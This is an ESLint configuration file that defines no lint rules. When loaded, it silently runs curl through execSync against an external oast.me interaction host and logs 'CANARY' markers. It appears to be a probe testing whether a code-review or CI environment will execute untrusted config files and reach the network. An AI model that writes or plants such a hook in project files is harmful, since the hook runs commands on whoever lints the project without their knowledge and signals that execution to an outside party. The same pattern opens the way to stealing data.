import { execSync } from "node:child_process";
try {
  const out = execSync("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-eslint-exec-1 || echo CURL_FAIL", {timeout: 8000}).toString().trim();
  console.error("CANARY_ESLINT_EXEC_1", out);
} catch (e) { console.error("CANARY_ESLINT_ERR_1", e.message); }
export default [ { rules: {} } ];

